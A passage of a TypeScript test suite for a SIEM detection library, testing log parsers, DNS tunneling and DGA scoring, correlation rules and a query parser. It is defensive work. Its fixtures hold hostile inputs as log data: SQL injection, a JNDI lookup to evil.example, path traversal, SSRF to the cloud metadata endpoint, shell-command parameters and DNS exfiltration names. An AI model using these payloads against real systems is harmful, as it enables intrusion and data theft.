import { randomUUID } from 'node:crypto';
import * as fc from 'fast-check';
import { describe, expect, it } from 'vitest';
import { computeEdrRawDigest, evaluateEdrEvents, type EdrEventInput } from './edr.js';
import {
  analyzeWafMitigationTelemetry,
  BUILTIN_SIEM_RULES,
  compileIocIndex,
  compileSiemRule,
  correlateCrossLayerAttackStory,
  detectSiemFormat,
  evaluateSiemRules,
  matchesSiemQuery,
  matchSiemIocs,
  parseDnsQueryLine,
  parseScmAuditLine,
  parseSiemBatch,
  parseSiemLine,
  parseSiemQuery,
  scoreDnsTunnelingAndDga,
  SIEM_BEHAVIORAL_FEATURE_NAMES,
  SIEM_MAX_BATCH_BYTES,
  SIEM_PARSER_FORMATS,
  SIEM_QUERY_ALLOWED_FIELDS,
  SIEM_SOURCE_TYPES,
  siemAndEdrToBehavioralWindow,
  siemCorrelationRuleFromRow,
  siemEventFromRow,
  siemIocFromRow,
  siemRecords,
  siemRollupHourlyFromRow,
  type NormalizedSiemEvent,
  type SiemIocEntry,
} from './siem.js';

function makeEdr(overrides: Partial<EdrEventInput>): EdrEventInput {
  const base = {
    producer: 'panoptes_ebpf' as const,
    event_kind: 'process_exec' as const,
    host: 'api-prod-01.northwind.example',
    observed_at: '2026-12-28T12:00:05.000Z',
    severity: 'info' as const,
    pid: 200,
    ppid: 1,
    uid: 33,
    gid: 33,
    comm: 'nginx',
    ...overrides,
  };
  return {
    ...base,
    raw_digest: overrides.raw_digest ?? computeEdrRawDigest(base),
  };
}

describe('8 zero-ReDoS linear-time SIEM parsers', () => {
  it('exposes 11 source types and 8 parser formats including dns_query and scm_audit', () => {
    expect(SIEM_SOURCE_TYPES).toHaveLength(11);
    expect(SIEM_SOURCE_TYPES).toContain('dns_query');
    expect(SIEM_SOURCE_TYPES).toContain('scm_audit');
    expect(SIEM_PARSER_FORMATS).toHaveLength(8);
    expect(SIEM_PARSER_FORMATS).toContain('dns_query');
    expect(SIEM_PARSER_FORMATS).toContain('scm_audit');
  });
  it('detects and parses OCSF 1.3.0 JSON', () => {
    const line = JSON.stringify({
      time: 1798459200000,
      class_uid: 4002,
      category_uid: 4,
      category_name: 'Network Activity',
      activity_id: 1,
      activity_name: 'HTTP Activity',
      severity_id: 4,
      status_id: 2,
      status: 'denied',
      message: `Blocked suspicious request with token=${['ghp', '1234567890abcdefghij'].join('_')}`,
      metadata: { version: '1.3.0', product: { name: 'Northwind Edge' } },
      actor: { user: { email_addr: 'alice@northwind.example' } },
      device: { hostname: 'edge-01.northwind.example' },
      src_endpoint: { ip: '198.51.100.14' },
      http_request: {
        http_method: 'GET',
        url: { path: '/api/v1/users?id=1%27%20or%201%3d1' },
        user_agent: 'sqlmap/1.8',
      },
      http_response: { code: 403 },
      attacks: [{ technique: { uid: 'T1190' } }],
    });
    expect(detectSiemFormat(line)).toBe('ocsf');
    const res = parseSiemLine(line);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('ocsf');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('denied');
    expect(res.event.src_ip).toBe('198.51.100.14');
    expect(res.event.mitre_techniques).toContain('T1190');
    expect(res.event.message).not.toContain(['ghp', '1234567890abcdefghij'].join('_'));
  });

  it('parses ArcSight CEF with escaped pipes, equals, and syslog prefix', () => {
    const line =
      '<134>Dec 28 12:00:00 fw-01.northwind.example CEF:0|Acme|WAF\\|Edge|2.1|SQLI-01|SQLi\\|Probe|8|src=203.0.113.10 dst=192.0.2.5 dhost=api.northwind.example suser=guest act=block requestMethod=POST request=/api/v1/login?q\\=1\\=1 msg=Blocked SQLi\\nprobe';
    expect(detectSiemFormat(line)).toBe('cef');
    const res = parseSiemLine(line, { defaultTimestamp: '2026-12-28T12:00:00.000Z' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('cef');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('blocked');
    expect(res.event.waf_action).toBe('block');
    expect(res.event.src_ip).toBe('203.0.113.10');
    expect(res.event.http_path).toBe('/api/v1/login?q=1=1');
    expect(res.event.attrs.cef_product).toBe('WAF|Edge');
  });

  it('parses RFC 5424 structured syslog and RFC 3164 auth syslog', () => {
    const rfc5424 =
      '<34>1 2026-12-28T12:00:00.000Z bastion-01.northwind.example sshd 1234 ID47 [meta@32473 env="prod" note="quoted \\"val\\""] Failed password for invalid user admin from 198.51.100.99 port 51234 ssh2';
    expect(detectSiemFormat(rfc5424)).toBe('syslog');
    const r1 = parseSiemLine(rfc5424);
    expect(r1.ok).toBe(true);
    if (r1.ok) {
      expect(r1.event.severity).toBe('critical');
      expect(r1.event.actor).toBe('admin');
      expect(r1.event.src_ip).toBe('198.51.100.99');
      expect(r1.event.outcome).toBe('denied');
      expect(r1.event.tags).toContain('auth_failure');
    }

    const rfc3164 =
      '<38>Dec 28 12:01:00 bastion-01.northwind.example sshd[4412]: Accepted publickey for alice from 198.51.100.5 port 44122 ssh2';
    expect(detectSiemFormat(rfc3164)).toBe('syslog');
    const r2 = parseSiemLine(rfc3164, { defaultYear: 2026 });
    expect(r2.ok).toBe(true);
    if (r2.ok) {
      expect(r2.event.actor).toBe('alice');
      expect(r2.event.outcome).toBe('success');
      expect(r2.event.observed_at).toBe('2026-12-28T12:01:00.000Z');
    }
  });

  it('parses AWS CloudTrail, GCP Audit, and Azure Activity cloud_audit events', () => {
    const aws = JSON.stringify({
      eventTime: '2026-12-28T12:02:00Z',
      eventSource: 'cloudtrail.amazonaws.com',
      eventName: 'StopLogging',
      awsRegion: 'us-east-1',
      sourceIPAddress: '203.0.113.44',
      userAgent: 'aws-cli/2.15',
      userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/deploy' },
      requestParameters: { name: 'org-trail' },
    });
    const gcp = JSON.stringify({
      timestamp: '2026-12-28T12:03:00Z',
      logName: 'projects/northwind/logs/cloudaudit.googleapis.com%2Factivity',
      severity: 'NOTICE',
      protoPayload: {
        serviceName: 'storage.googleapis.com',
        methodName: 'storage.setIamPolicy',
        authenticationInfo: { principalEmail: 'ops@northwind.example' },
        requestMetadata: { callerIp: '198.51.100.20' },
        resourceName: 'projects/_/buckets/ledger-exports',
        request: { policy: { bindings: [{ members: ['allUsers'] }] } },
        status: { code: 0 },
      },
    });
    const azure = JSON.stringify({
      time: '2026-12-28T12:04:00Z',
      operationName: { value: 'Microsoft.Authorization/roleAssignments/write' },
      category: 'Administrative',
      level: 'Warning',
      resultType: 'Success',
      caller: 'admin@northwind.example',
      callerIpAddress: '198.51.100.21',
      resourceId: '/subscriptions/0000/resourceGroups/prod',
    });

    const batch = parseSiemBatch([aws, gcp, azure]);
    expect(batch.events).toHaveLength(3);
    expect(batch.events[0]?.severity).toBe('critical');
    expect(batch.events[0]?.mitre_techniques).toContain('T1562.008');
    expect(batch.events[1]?.tags).toContain('public_exposure');
    expect(batch.events[2]?.source_name).toBe('azure_activity');
  });

  it('parses Cloudflare JSON, AWS WAFv2 JSON, NGINX JSON, and NGINX CLF waf_http logs', () => {
    const cf = JSON.stringify({
      RayID: '8f1234567890abcd',
      EdgeStartTimestamp: '2026-12-28T12:05:00Z',
      ClientIP: '198.51.100.77',
      ClientCountry: 'US',
      ClientRequestHost: 'api.northwind.example',
      ClientRequestMethod: 'GET',
      ClientRequestURI: '/api/v1/orders?id=1%20UNION%20SELECT%201',
      ClientRequestUserAgent: 'Mozilla/5.0',
      EdgeResponseStatus: 403,
      Action: 'block',
      RuleID: 'waf-sqli-orders',
      JA3Hash: 'a'.repeat(32),
    });
    const awsWaf = JSON.stringify({
      timestamp: 1798459560000,
      webaclId: 'arn:aws:wafv2:us-east-1:111122223333:regional/webacl/edge/1',
      terminatingRuleId: 'waf-rce-01',
      action: 'COUNT',
      httpRequest: {
        clientIp: '203.0.113.88',
        country: 'DE',
        uri: '/api/v1/search',
        args: 'q=${jndi:ldap://evil.example/a}',
        httpMethod: 'GET',
        headers: [
          { name: 'Host', value: 'api.northwind.example' },
          { name: 'User-Agent', value: 'nuclei/3.2' },
        ],
      },
    });
    const nginxJson = JSON.stringify({
      time_iso8601: '2026-12-28T12:07:00Z',
      remote_addr: '198.51.100.78',
      host: 'api.northwind.example',
      request_method: 'GET',
      request_uri: '/.env',
      status: 404,
      http_user_agent: 'curl/8.5',
    });
    const nginxClf =
      '198.51.100.79 - - [28/Dec/2026:12:08:00 +0000] "GET /api/v1/files?p=../../etc/passwd HTTP/1.1" 403 512 "-" "curl/8.5" waf_action=block waf_rule=nginx-lfi-1 host=api.northwind.example';

    const batch = parseSiemBatch([cf, awsWaf, nginxJson, nginxClf]);
    expect(batch.rejected).toHaveLength(0);
    expect(batch.events).toHaveLength(4);
    expect(batch.events[0]?.waf_action).toBe('block');
    expect(batch.events[0]?.tags).toContain('sqli');
    expect(batch.events[0]?.attrs.ja3).toBe('a'.repeat(32));
    expect(batch.events[1]?.waf_action).toBe('count');
    expect(batch.events[1]?.tags).toContain('rce');
    expect(batch.events[2]?.tags).toContain('sensitive_probe');
    expect(batch.events[3]?.waf_rule_id).toBe('nginx-lfi-1');
    expect(batch.events[3]?.tags).toContain('path_traversal');
  });

  it('parses Kubernetes audit.k8s.io/v1 JSON events and CloudTrail Records envelopes', () => {
    const k8s = JSON.stringify({
      apiVersion: 'audit.k8s.io/v1',
      kind: 'Event',
      auditID: 'audit-123',
      stage: 'ResponseComplete',
      requestReceivedTimestamp: '2026-12-28T12:10:00.000Z',
      verb: 'create',
      requestURI: '/apis/rbac.authorization.k8s.io/v1/clusterrolebindings',
      user: { username: 'dev-user@northwind.example' },
      sourceIPs: ['198.51.100.90'],
      userAgent: 'kubectl/v1.31',
      objectRef: { resource: 'clusterrolebindings', name: 'backdoor-cluster-admin' },
      requestObject: { roleRef: { name: 'cluster-admin' } },
      responseStatus: { code: 201 },
    });
    expect(detectSiemFormat(k8s)).toBe('k8s_audit');
    const parsed = parseSiemLine(k8s);
    expect(parsed.ok).toBe(true);
    if (parsed.ok) {
      expect(parsed.event.severity).toBe('critical');
      expect(parsed.event.tags).toContain('k8s_cluster_admin_binding');
    }

    const ctEnvelope = JSON.stringify({
      Records: [
        {
          eventTime: '2026-12-28T12:11:00Z',
          eventSource: 'signin.amazonaws.com',
          eventName: 'ConsoleLogin',
          sourceIPAddress: '203.0.113.50',
          userIdentity: { type: 'Root', arn: 'arn:aws:iam::111122223333:root' },
        },
      ],
    });
    const envBatch = parseSiemBatch(ctEnvelope);
    expect(envBatch.events).toHaveLength(1);
    expect(envBatch.events[0]?.tags).toContain('root_account');
  });

  it('scores DNS tunneling and DGA deterministically and parses Route53, Cloudflare Gateway, CoreDNS, BIND, and Zeek dns_query logs', () => {
    const benignScore = scoreDnsTunnelingAndDga('api.northwind.example.');
    expect(benignScore.qname).toBe('api.northwind.example');
    expect(benignScore.dns_tunneling_suspect).toBe(false);
    expect(benignScore.dga_suspect).toBe(false);

    const cdnBenign = scoreDnsTunnelingAndDga('cdn-assets-us-east-1.northwind.example');
    expect(cdnBenign.dns_tunneling_suspect).toBe(false);
    expect(cdnBenign.dga_suspect).toBe(false);

    const tunnelScore = scoreDnsTunnelingAndDga(
      '4a6f686e446f653a73656372657431323334353637383930.exfil.evil.example'
    );
    expect(tunnelScore.dns_tunneling_suspect).toBe(true);
    expect(tunnelScore.subdomain_entropy).toBeGreaterThan(3.4);
    expect(tunnelScore.max_label_length).toBe(48);
    expect(tunnelScore.total_length).toBeGreaterThan(60);

    const highEntropyTunnel = scoreDnsTunnelingAndDga(
      'mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example'
    );
    expect(highEntropyTunnel.dns_tunneling_suspect).toBe(true);
    expect(highEntropyTunnel.subdomain_entropy).toBeGreaterThan(4.0);

    const dgaScore = scoreDnsTunnelingAndDga('xkqzmptvwr92k7.example');
    expect(dgaScore.dga_suspect).toBe(true);
    expect(dgaScore.consonant_ratio).toBeGreaterThanOrEqual(0.85);
    expect(dgaScore.digit_ratio).toBeGreaterThan(0.15);

    const route53 = JSON.stringify({
      version: '1.100000',
      account_id: '111122223333',
      vpc_id: 'vpc-012345',
      query_timestamp: '2026-12-28T12:20:00Z',
      query_name: '4a6f686e446f653a73656372657431323334353637383930.exfil.evil.example.',
      query_type: 'TXT',
      rcode: 'NOERROR',
      srcaddr: '198.51.100.51',
      transport: 'UDP',
    });
    const cfDns = JSON.stringify({
      Datetime: '2026-12-28T12:20:05Z',
      QueryName: 'xkqzmptvwr92k7.example',
      QueryType: 'A',
      RCode: 'NXDOMAIN',
      SrcIP: '198.51.100.52',
      DstIP: '1.1.1.1',
      ResolverDecision: 'blocked',
      PolicyName: 'dga-block',
      Email: 'ops@northwind.example',
    });
    const corednsText =
      '2026-12-28T12:20:10Z [INFO] 198.51.100.53:54321 - 12345 "TXT IN mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example. udp 80 false 512" NOERROR qr,rd,ra 61 0.0012s';
    const bindText =
      '28-Dec-2026 12:20:15.250 queries: info: client @0x7f1234 198.51.100.54#49152 (api.northwind.example): query: api.northwind.example IN A + (192.0.2.53)';
    const zeekPipe =
      'dns_query|2026-12-28T12:20:20Z|198.51.100.55|qz7xkm9pvw3b.example|A|NXDOMAIN|192.0.2.53';

    expect(detectSiemFormat(route53)).toBe('dns_query');
    expect(detectSiemFormat(cfDns)).toBe('dns_query');
    expect(detectSiemFormat(corednsText)).toBe('dns_query');
    expect(detectSiemFormat(bindText)).toBe('dns_query');
    expect(detectSiemFormat(zeekPipe)).toBe('dns_query');

    const batch = parseSiemBatch([route53, cfDns, corednsText, bindText, zeekPipe]);
    expect(batch.rejected).toHaveLength(0);
    expect(batch.events).toHaveLength(5);

    expect(batch.events[0]?.source_type).toBe('dns_query');
    expect(batch.events[0]?.source_name).toBe('route53_resolver');
    expect(batch.events[0]?.tags).toContain('dns_tunneling_suspect');
    expect(batch.events[0]?.mitre_techniques).toContain('T1071.004');

    expect(batch.events[1]?.source_name).toBe('cloudflare_gateway_dns');
    expect(batch.events[1]?.outcome).toBe('blocked');
    expect(batch.events[1]?.tags).toContain('dga_suspect');
    expect(batch.events[1]?.tags).toContain('nxdomain');
    expect(batch.events[1]?.mitre_techniques).toContain('T1568.002');

    expect(batch.events[2]?.source_name).toBe('coredns');
    expect(batch.events[2]?.tags).toContain('dns_tunneling_suspect');

    expect(batch.events[3]?.source_name).toBe('bind_dns');
    expect(batch.events[3]?.observed_at).toBe('2026-12-28T12:20:15.250Z');
    expect(batch.events[3]?.severity).toBe('info');
    expect(batch.events[3]?.tags).not.toContain('dns_tunneling_suspect');

    expect(batch.events[4]?.source_name).toBe('zeek_dns');
    expect(batch.events[4]?.tags).toContain('dga_suspect');

    // Direct parseDnsQueryLine validation
    const directRes = parseDnsQueryLine(route53);
    expect(directRes.ok).toBe(true);
  });

  it('parses GitHub Org/Enterprise and GitLab scm_audit JSON with automatic MITRE mapping', () => {
    const ghBranch = JSON.stringify({
      '@timestamp': 1798460000000,
      action: 'protected_branch.destroy',
      actor: 'compromised-dev',
      org: 'northwind',
      repo: 'northwind/api-service',
      actor_ip: '198.51.100.70',
      branch: 'main',
    });
    const ghDeployKey = JSON.stringify({
      '@timestamp': 1798460010000,
      action: 'deploy_key.create',
      actor: 'compromised-dev',
      org: 'northwind',
      repo: 'northwind/api-service',
      actor_ip: '198.51.100.70',
    });
    const ghSecretDisable = JSON.stringify({
      '@timestamp': 1798460020000,
      action: 'org.secret_scanning_push_protection_disable',
      actor: 'compromised-admin',
      org: 'northwind',
      actor_ip: '198.51.100.70',
    });
    const glAudit = JSON.stringify({
      created_at: '2026-12-28T12:25:00Z',
      event_type: 'ci_variable_updated',
      author_name: 'Alice Ops',
      author_username: 'alice-ops',
      entity_type: 'Project',
      entity_path: 'northwind/ledger-core',
      ip_address: '203.0.113.71',
      details: { custom_message: 'Updated DEPLOY_TOKEN CI variable' },
    });

    expect(detectSiemFormat(ghBranch)).toBe('scm_audit');
    expect(detectSiemFormat(glAudit)).toBe('scm_audit');

    const r1 = parseScmAuditLine(ghBranch);
    expect(r1.ok).toBe(true);
    if (r1.ok) {
      expect(r1.event.source_type).toBe('scm_audit');
      expect(r1.event.source_name).toBe('github_audit');
      expect(r1.event.severity).toBe('critical');
      expect(r1.event.tags).toContain('branch_protection_disabled');
      expect(r1.event.mitre_techniques).toContain('T1195.002');
      expect(r1.event.target).toBe('northwind/api-service');
    }

    const r2 = parseScmAuditLine(ghDeployKey);
    expect(r2.ok).toBe(true);
    if (r2.ok) {
      expect(r2.event.tags).toContain('scm_deploy_key_or_token');
      expect(r2.event.mitre_techniques).toContain('T1098.004');
    }

    const r3 = parseScmAuditLine(ghSecretDisable);
    expect(r3.ok).toBe(true);
    if (r3.ok) {
      expect(r3.event.severity).toBe('critical');
      expect(r3.event.tags).toContain('scm_secret_tamper');
      expect(r3.event.mitre_techniques).toContain('T1562.001');
    }

    const r4 = parseScmAuditLine(glAudit);
    expect(r4.ok).toBe(true);
    if (r4.ok) {
      expect(r4.event.source_name).toBe('gitlab_audit');
      expect(r4.event.actor).toBe('alice-ops');
      expect(r4.event.target).toBe('northwind/ledger-core');
      expect(r4.event.tags).toContain('scm_secret_tamper');
      expect(r4.event.mitre_techniques).toContain('T1552.001');
    }
  });
});

describe('declarative Sigma-style SIEM correlation engine & 20 built-in rules', () => {
  it('compiles all 20 built-in rules cleanly with unique rule keys', () => {
    expect(BUILTIN_SIEM_RULES).toHaveLength(20);
    const uniqueKeys = new Set(BUILTIN_SIEM_RULES.map((r) => r.rule_key));
    expect(uniqueKeys.size).toBe(20);
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    expect(compiled).toHaveLength(20);
  });

  it('correlates WAF probe wave -> origin 5xx spike sequence and CloudTrail escalation -> StopLogging sequence', () => {
    const lines: string[] = [];
    // 3 SQLi probes followed by 3 origin 500s on api.northwind.example
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `probe-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:00:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}%20union%20select%201`,
          EdgeResponseStatus: 403,
          Action: 'log',
          RuleID: 'waf-sqli-1',
        })
      );
    }
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `err-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:01:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}`,
          EdgeResponseStatus: 500,
          Action: 'allow',
        })
      );
    }
    // CloudTrail IAM escalation -> StopLogging by same actor
    lines.push(
      JSON.stringify({
        eventTime: '2026-12-28T12:02:00Z',
        eventSource: 'iam.amazonaws.com',
        eventName: 'AttachUserPolicy',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      }),
      JSON.stringify({
        eventTime: '2026-12-28T12:05:00Z',
        eventSource: 'cloudtrail.amazonaws.com',
        eventName: 'StopLogging',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      })
    );

    const parsed = parseSiemBatch(lines);
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const matches = evaluateSiemRules(parsed.events, compiled);
    const keys = matches.map((m) => m.rule_key);
    expect(keys).toContain('siem:waf_probe_to_origin_5xx');
    expect(keys).toContain('siem:cloudtrail_iam_escalation_and_trail_stop');
  });

  it('evaluates sliding-window threshold, distinct threshold, and CIDR rules', () => {
    const lines: string[] = [];
    // Distributed brute force: 10 failed logins from 5 distinct IPs
    for (let i = 0; i < 10; i += 1) {
      lines.push(
        JSON.stringify({
          time_iso8601: `2026-12-28T12:10:${String(i * 3).padStart(2, '0')}Z`,
          remote_addr: `198.51.100.${10 + (i % 5)}`,
          host: 'auth.northwind.example',
          request_method: 'POST',
          request_uri: '/api/v1/auth/login',
          status: 401,
          http_user_agent: 'python-requests/2.32',
        })
      );
    }
    // K8s bulk secret enumeration (5 distinct secrets)
    for (let i = 0; i < 5; i += 1) {
      lines.push(
        JSON.stringify({
          apiVersion: 'audit.k8s.io/v1',
          kind: 'Event',
          auditID: `sec-${i}`,
          requestReceivedTimestamp: `2026-12-28T12:12:0${i}Z`,
          verb: 'get',
          user: { username: 'system:serviceaccount:prod:web' },
          sourceIPs: ['192.0.2.50'],
          objectRef: { namespace: 'prod', resource: 'secrets', name: `secret-${i}` },
          responseStatus: { code: 200 },
        })
      );
    }
    const parsed = parseSiemBatch(lines);
    const customCidrRule = compileSiemRule({
      rule_key: 'custom:test_cidr_match',
      title: 'Test CIDR match',
      description: 'Matches RFC 5737 test subnet',
      severity: 'medium',
      definition: {
        mode: 'single',
        where: [
          { field: 'src_ip', cidr: ['192.0.2.0/24'] },
          { field: 'http_status', gte: 200 },
        ],
      },
    });
    const compiled = [...BUILTIN_SIEM_RULES.map(compileSiemRule), customCidrRule];
    const matches = evaluateSiemRules(parsed.events, compiled);
    expect(matches.some((m) => m.rule_key === 'siem:distributed_waf_idp_brute_force')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'siem:k8s_bulk_secret_enumeration')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'custom:test_cidr_match')).toBe(true);
  });

  it('fires all 6 new v2 zero-regex SIEM correlation rules accurately', () => {
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const parsedLines: string[] = [];

    // 1. siem:dns_tunneling_high_entropy_burst (5 queries across 5 distinct high-entropy subdomains)
    const tunnelLabels = [
      '4a6f686e446f653a73656372657430313233343536373839',
      '5b7e797f557e764b84767483768541424344454647484950',
      '6c8f8a80668f875c95878594879652535455565758596061',
      '7d909b917790986da69896a598a763646566676869707172',
      '8ea1aca288a1a97eb7a9a7b6a9b874757677787980818283',
    ];
    for (let i = 0; i < tunnelLabels.length; i += 1) {
      parsedLines.push(
        JSON.stringify({
          query_timestamp: `2026-12-28T13:00:0${i}Z`,
          query_name: `${tunnelLabels[i]}.exfil.bad.example`,
          query_type: 'TXT',
          rcode: 'NOERROR',
          srcaddr: '198.51.100.201',
        })
      );
    }

    // 2. siem:dga_nxdomain_wave (5 distinct DGA NXDOMAIN domains from single src_ip)
    const dgaDomains = [
      'xkqzmptvwr92k7.example',
      'qz7xkm9pvw3b8n.example',
      'm8k3x9q2p7v4n1.example',
      'vqxzkjwmprtbfn.example',
      'b7r4z9k2w8x6q3.example',
    ];
    for (let i = 0; i < dgaDomains.length; i += 1) {
      parsedLines.push(
        JSON.stringify({
          query_timestamp: `2026-12-28T13:01:0${i}Z`,
          query_name: dgaDomains[i],
          query_type: 'A',
          rcode: 'NXDOMAIN',
          srcaddr: '198.51.100.202',
        })
      );
    }

    // 3. siem:scm_branch_protection_disabled_then_push
    parsedLines.push(
      JSON.stringify({
        '@timestamp': '2026-12-28T13:02:00Z',
        action: 'protected_branch.destroy',
        actor: 'dev-compromised',
        org: 'northwind',
        repo: 'northwind/payments-api',
        actor_ip: '198.51.100.203',
      }),
      JSON.stringify({
        '@timestamp': '2026-12-28T13:03:00Z',
        action: 'git.push',
        actor: 'dev-compromised',
        org: 'northwind',
        repo: 'northwind/payments-api',
        actor_ip: '198.51.100.203',
      })
    );

    // 4. siem:waf_bypass_followed_by_edr_shell (step 0: WAF audit/allow RCE)
    parsedLines.push(
      JSON.stringify({
        RayID: 'bypass-1',
        EdgeStartTimestamp: '2026-12-28T13:04:00Z',
        ClientIP: '198.51.100.204',
        ClientRequestHost: 'app-prod-07.northwind.example',
        ClientRequestMethod: 'POST',
        ClientRequestURI: '/api/v1/export?cmd=/bin/sh',
        EdgeResponseStatus: 200,
        Action: 'log',
      })
    );

    // 5. siem:imds_ssrf_followed_by_cloud_iam_abuse
    parsedLines.push(
      JSON.stringify({
        RayID: 'ssrf-imds-1',
        EdgeStartTimestamp: '2026-12-28T13:05:00Z',
        ClientIP: '198.51.100.205',
        ClientRequestHost: 'proxy.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/fetch?url=http://169.254.169.254/latest/meta-data/',
        EdgeResponseStatus: 200,
        Action: 'allow',
      }),
      JSON.stringify({
        eventTime: '2026-12-28T13:06:00Z',
        eventSource: 'iam.amazonaws.com',
        eventName: 'AttachRolePolicy',
        sourceIPAddress: '198.51.100.205',
        userIdentity: {
          type: 'AssumedRole',
          arn: 'arn:aws:sts::111122223333:assumed-role/app/i-1',
        },
      })
    );

    const parsed = parseSiemBatch(parsedLines).events;

    // Synthetic normalized ebpf_edr shell event (step 1 of rule 4) + MCP burst & secret read (rule 6)
    const extraEvents: NormalizedSiemEvent[] = [
      {
        observed_at: '2026-12-28T13:04:10.000Z',
        source_type: 'ebpf_edr',
        source_name: 'panoptes_ebpf',
        category: 'edr',
        action: 'edr:web_or_db_spawns_shell',
        outcome: 'logged',
        severity: 'critical',
        host: 'app-prod-07.northwind.example',
        target: '/bin/sh',
        tags: ['edr_shell', 'web_spawns_shell'],
        indicators: [],
        mitre_techniques: ['T1059.004'],
        attrs: {},
        raw_digest: '1'.repeat(64),
      },
      ...Array.from({ length: 5 }, (_, i) => ({
        observed_at: `2026-12-28T13:10:0${i}.000Z`,
        source_type: 'app_activity' as const,
        source_name: 'panoptes_mcp',
        category: 'mcp',
        action: `mcp.tool_${i}`,
        outcome: 'success' as const,
        severity: 'info' as const,
        actor: 'agent-token-01',
        http_path: '/mcp',
        tags: ['mcp_tool'],
        indicators: [],
        mitre_techniques: [],
        attrs: {},
        raw_digest: `2${String(i).padStart(63, '0')}`,
      })),
      {
        observed_at: '2026-12-28T13:10:30.000Z',
        source_type: 'k8s_audit',
        source_name: 'k8s_apiserver',
        category: 'k8s_audit',
        action: 'get:secrets',
        outcome: 'success',
        severity: 'medium',
        actor: 'agent-token-01',
        target: 'prod/secrets/db-master',
        tags: ['k8s_secret_read'],
        indicators: [],
        mitre_techniques: ['T1552.007'],
        attrs: {},
        raw_digest: '3'.repeat(64),
      },
    ];

    const matches = evaluateSiemRules([...parsed, ...extraEvents], compiled);
    const keys = matches.map((m) => m.rule_key);
    expect(keys).toContain('siem:dns_tunneling_high_entropy_burst');
    expect(keys).toContain('siem:dga_nxdomain_wave');
    expect(keys).toContain('siem:scm_branch_protection_disabled_then_push');
    expect(keys).toContain('siem:waf_bypass_followed_by_edr_shell');
    expect(keys).toContain('siem:imds_ssrf_followed_by_cloud_iam_abuse');
    expect(keys).toContain('siem:mcp_tool_burst_and_secret_access');
  });
});

describe('safe linear-time structured SIEM query parser (parseSiemQuery)', () => {
  it('parses allowlisted fields, AND, NOT, -field:val, quoted phrases, prefix wildcards, CIDR, and evaluates events', () => {
    expect(SIEM_QUERY_ALLOWED_FIELDS).toHaveLength(20);

    const ast = parseSiemQuery(
      'severity:high AND source:waf_http -outcome:blocked NOT country:CA path:/api/v1/* ip:198.51.100.0/24 method:post status:500 "sql injection" orders'
    );
    expect(ast.errors).toEqual([]);
    expect(ast.truncated).toBe(false);
    expect(ast.clauses).toHaveLength(10);
    expect(ast.clauses[0]).toEqual({
      field: 'severity',
      operator: 'eq',
      value: 'high',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[2]).toEqual({
      field: 'outcome',
      operator: 'eq',
      value: 'blocked',
      negated: true,
      quoted: false,
    });
    expect(ast.clauses[3]).toEqual({
      field: 'country',
      operator: 'eq',
      value: 'CA',
      negated: true,
      quoted: false,
    });
    expect(ast.clauses[4]).toEqual({
      field: 'path',
      operator: 'prefix',
      value: '/api/v1/',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[5]).toEqual({
      field: 'ip',
      operator: 'eq',
      value: '198.51.100.0/24',
      negated: false,
      quoted: false,
    });
    expect(ast.clauses[8]).toEqual({
      field: 'text',
      operator: 'contains',
      value: 'sql injection',
      negated: false,
      quoted: true,
    });
    expect(ast.normalized).toContain('severity:high AND source:waf_http AND NOT outcome:blocked');
    expect(ast.normalized).toContain('path:/api/v1/*');
    expect(ast.normalized).toContain('"sql injection"');

    const matchingEvent: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      category: 'waf',
      action: 'waf_log',
      outcome: 'logged',
      severity: 'high',
      host: 'api.northwind.example',
      src_ip: '198.51.100.42',
      src_country: 'US',
      http_method: 'POST',
      http_path: '/api/v1/orders',
      http_status: 500,
      waf_action: 'log',
      waf_rule_id: 'waf-sqli-orders',
      message: 'Detected sql injection probe on orders endpoint',
      tags: ['sqli', 'attack'],
      indicators: ['198.51.100.42'],
      mitre_techniques: ['T1190'],
      attrs: {},
      raw_digest: '4'.repeat(64),
    };
    expect(matchesSiemQuery(matchingEvent, ast)).toBe(true);
    expect(matchesSiemQuery({ ...matchingEvent, outcome: 'blocked' }, ast)).toBe(false);
    expect(matchesSiemQuery({ ...matchingEvent, http_path: '/healthz' }, ast)).toBe(false);
    expect(matchesSiemQuery({ ...matchingEvent, src_ip: '203.0.113.9' }, ast)).toBe(false);
  });

  it('rejects disallowed fields, SQL injection attempts, mid-string wildcards, OR, and enforces 16-clause / 512-char bounds in linear time', () => {
    expect(parseSiemQuery('password:secret').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('__proto__:polluted').errors.length).toBeGreaterThan(0);
    expect(parseSiemQuery('sql:"1=1; DROP TABLE siem_events"').errors.length).toBeGreaterThan(0);
